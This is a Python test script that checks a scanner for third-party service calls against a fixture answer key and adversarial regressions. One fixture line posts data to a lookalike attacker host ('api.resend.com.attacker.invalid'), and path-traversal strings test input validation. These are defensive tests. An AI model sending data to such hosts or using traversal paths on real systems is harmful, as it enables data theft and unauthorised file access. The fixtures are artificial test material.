"""Fixture accuracy plus small adversarial regressions. No network or SDK calls."""
import json
import tempfile
from pathlib import Path
from scanner import HERE, UNKNOWN, get_evidence, scan_repo


def verify():
    key = json.loads((HERE / "fixtures/answer_key.json").read_text())
    scan = scan_repo(HERE / "fixtures/notewell")
    active = {f["service"] for f in scan["findings"] if f["status"] == "active_call"}
    expected = set(key["active_services"])
    found, missed, false_positives = active & expected, expected - active, active - expected
    precision = len(found) / len(active) if active else 0.0
    recall = len(found) / len(expected)
    leak = key["hidden_leak"]
    hidden_flagged = any(f["service"] == leak["service"] and any(
        e["file"] == leak["file"] and e["line"] == leak["line"] and leak["risk"] in e.get("risk_flags", [])
        for e in f["evidence"]) for f in scan["findings"])
    print(f"Services found vs expected: {len(found)}/{len(expected)}")
    print("Found:", ", ".join(sorted(active)))
    print("Missed services:", sorted(missed))
    print("False positives:", sorted(false_positives))
    print(f"Precision: {precision:.3f}; Recall: {recall:.3f}")
    print("Hidden transcript leak flagged:", hidden_flagged)
    print(f"Scan time: {scan['elapsed_seconds']:.6f} seconds")
    assert not missed and not false_positives and hidden_flagged
    assert not set(key["comment_only"]) & {f["service"] for f in scan["findings"]}
    assert {f["service"] for f in scan["findings"] if f["status"] == "declared_but_unused"} == set(key["declared_unused"])
    for f in scan["findings"]:
        if f["service"] in key["expected_data"]:
            assert set(key["expected_data"][f["service"]]) <= set(f["data_types"]), f
        for e in f["evidence"]:
            proof = get_evidence(scan, f["service"], e["file"], e["line"])
            original = (HERE / "fixtures/notewell" / e["file"]).read_text().splitlines()[e["line"] - 1]
            assert next(x["text"] for x in proof["lines"] if x["highlight"]) == original
    resend = next(f for f in scan["findings"] if f["service"] == "Resend")
    assert any(e["kind"] == "http_call" for e in resend["evidence"])
    regressions()
    verify_comparison(scan, key)
    verify_tool_boundary()
    output = HERE / "artifacts"
    output.mkdir(exist_ok=True)
    result = {"found": sorted(found), "missed": sorted(missed), "false_positives": sorted(false_positives),
              "precision": precision, "recall": recall, "hidden_leak_flagged": hidden_flagged,
              "scan_seconds": scan["elapsed_seconds"], "regressions": "passed", "scan_id": scan["scan_id"]}
    (output / "verification.json").write_text(json.dumps(result, indent=2) + "\n")
    print("PASS: exact evidence, data clues, raw HTTP, decoys, and regression checks")


def verify_comparison(scan, key):
    # Synthetic unit inputs only; these are NOT a baseline AI answer or demo result.
    from compare import score, unverified
    synthetic = {"recorded": True, "services": [
        {"service": "OpenAI", "data_types": ["Invented data category"], "evidence": [{"file": "bad.py", "line": 999}]},
        {"service": "OpenAI"}, {"service": "InventedVendor"},
    ]}
    result = score(synthetic, key)
    assert result["found_count"] == 1 and result["missed_count"] == 5 and result["invented_count"] == 1
    assert result["precision"] == 0.5
    flags = unverified(synthetic, scan)
    assert len(flags) == 4, flags
    assert not unverified(scan, scan)
    try:
        score({"recorded": False, "services": []}, key)
    except ValueError:
        pass
    else:
        raise AssertionError("Unrecorded answer was scored")


def regressions():
    with tempfile.TemporaryDirectory() as folder:
        root = Path(folder)
        file = root / "example.py"
        # Unknown input stays unknown, imported aliases work, arguments shadow SDK modules.
        file.write_text('''from openai import OpenAI as AI
import sentry_sdk as errors
import requests as http
client = AI()
def send(data):
    client.responses.create(input=data)
def shadow(errors):
    errors.capture_event({"body": "not a vendor call"})
# import anthropic
# anthropic.Anthropic().messages.create(messages=[])
"""http.post('https://api.resend.com/emails')"""
http.post("https://api.resend.com.attacker.invalid", json={"email": "fake"})
''')
        scan = scan_repo(root)
        active = [f for f in scan["findings"] if f["status"] == "active_call"]
        assert len(active) == 1 and active[0]["service"] == "OpenAI"
        assert active[0]["data_types"] == [UNKNOWN]
        assert "Anthropic" not in {f["service"] for f in scan["findings"]}
        before = get_evidence(scan, "OpenAI", "example.py", 6)
        file.write_text("# Changed after the scan\n")
        assert get_evidence(scan, "OpenAI", "example.py", 6) == before, "Evidence must use captured source"
        try:
            get_evidence(scan, "OpenAI", "../../private.txt", 1)
        except ValueError:
            pass
        else:
            raise AssertionError("Unrecorded evidence path accepted")


def verify_tool_boundary():
    import tools
    original = tools.ARTIFACTS
    with tempfile.TemporaryDirectory() as folder:
        try:
            tools.ARTIFACTS = Path(folder)
            try:
                tools.scan_repo(str(HERE))
            except ValueError:
                pass
            else:
                raise AssertionError("Out-of-scope repository accepted")
            entry = json.loads((Path(folder) / "tool_calls.jsonl").read_text())
            assert entry["tool"] == "scan_repo" and "error" in entry
            try:
                tools.generate_report("../../bad")
            except ValueError:
                pass
            else:
                raise AssertionError("Invalid scan ID accepted")
        finally:
            tools.ARTIFACTS = original


if __name__ == "__main__":
    verify()
